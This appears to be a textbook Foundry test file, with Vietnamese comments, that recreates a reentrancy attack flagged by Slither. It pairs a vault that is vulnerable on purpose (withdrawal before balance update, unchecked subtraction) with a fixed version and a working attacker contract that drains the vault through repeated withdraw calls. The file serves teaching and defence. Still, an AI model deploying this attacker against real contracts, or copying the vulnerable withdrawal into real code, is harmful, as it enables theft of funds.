// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {console2 as console} from "forge-std/console2.sol";
import {Test} from "forge-std/Test.sol";
import {KhoDoiCoLoi} from "./ViDuLoi.sol";

// Bản dùng unchecked cho phép trừ, mô phỏng hành vi trước Solidity 0.8 (tràn số im lặng). Lỗi gọi lại ở
// đây rút cạn được kho.
contract KhoDoiUnchecked {
    mapping(address => uint256) public soDu;

    function nap() external payable {
        soDu[msg.sender] += msg.value;
    }

    function rut(uint256 luong) external {
        require(soDu[msg.sender] >= luong, "thieu so du");
        (bool ok,) = msg.sender.call{value: luong}("");
        require(ok, "chuyen that bai");
        unchecked {
            soDu[msg.sender] -= luong; // tràn số im lặng như trước 0.8
        }
    }
}

// Bản sửa: cập nhật số dư TRƯỚC khi gọi ra ngoài (mẫu checks-effects-interactions).
contract KhoDoiDaSua {
    mapping(address => uint256) public soDu;

    function nap() external payable {
        soDu[msg.sender] += msg.value;
    }

    function rut(uint256 luong) external {
        require(soDu[msg.sender] >= luong, "thieu so du");
        soDu[msg.sender] -= luong;
        (bool ok,) = msg.sender.call{value: luong}("");
        require(ok, "chuyen that bai");
    }
}

// Kẻ tấn công tổng quát: gọi lại rut() trong hàm nhận ETH chừng nào kho còn tiền.
contract KeTanCong {
    address kho;
    uint256 public soLanRut;

    constructor(address _kho) {
        kho = _kho;
    }

    function tanCong() external payable {
        (bool a,) = kho.call{value: 1 ether}(abi.encodeWithSignature("nap()"));
        require(a);
        (bool b,) = kho.call(abi.encodeWithSignature("rut(uint256)", 1 ether));
        require(b, "rut that bai");
    }

    receive() external payable {
        if (kho.balance >= 1 ether) {
            soLanRut++;
            (bool ok,) = kho.call(abi.encodeWithSignature("rut(uint256)", 1 ether));
            require(ok, "rut lai that bai");
        }
    }
}

// Mục 12.3: tái hiện khai thác gọi lại mà Slither phát hiện ở ViDuLoi.sol.
// Chạy từ thư mục code: forge test --match-path 'ch12/slither/Reentrancy.t.sol' -vv
contract ReentrancyTest is Test {
    function _nap5(address kho) internal {
        vm.deal(address(0xD1), 5 ether);
        vm.prank(address(0xD1));
        (bool ok,) = kho.call{value: 5 ether}(abi.encodeWithSignature("nap()"));
        require(ok);
    }

    // Bản unchecked (như trước 0.8): gọi lại rút cạn kho
    function test_Unchecked() public {
        KhoDoiUnchecked kho = new KhoDoiUnchecked();
        _nap5(address(kho));
        KeTanCong eve = new KeTanCong(address(kho));
        vm.deal(address(eve), 1 ether);
        console.log("UNCHECKED");
        console.log("kho_truoc", address(kho).balance);
        eve.tanCong();
        console.log("so_lan_rut_lai", eve.soLanRut());
        console.log("kho_sau", address(kho).balance);
        console.log("eve_co", address(eve).balance);
    }

    // Bản -= có kiểm của 0.8 (ViDuLoi.sol): khai thác bị chặn một phần do tràn số làm giao dịch hủy
    function test_Checked() public {
        KhoDoiCoLoi kho = new KhoDoiCoLoi();
        _nap5(address(kho));
        KeTanCong eve = new KeTanCong(address(kho));
        vm.deal(address(eve), 1 ether);
        console.log("CHECKED_0_8");
        vm.expectRevert();
        eve.tanCong();
        console.log("khai_thac_bi_huy_do_tran_so true");
        console.log("kho_van_con", address(kho).balance);
    }

    // Bản sửa thứ tự: khai thác bị chặn ngay ở phép kiểm số dư
    function test_DaSua() public {
        KhoDoiDaSua kho = new KhoDoiDaSua();
        _nap5(address(kho));
        KeTanCong eve = new KeTanCong(address(kho));
        vm.deal(address(eve), 1 ether);
        console.log("DA_SUA");
        vm.expectRevert();
        eve.tanCong();
        console.log("khai_thac_bi_chan true");
        console.log("kho_van_con", address(kho).balance);
    }
}
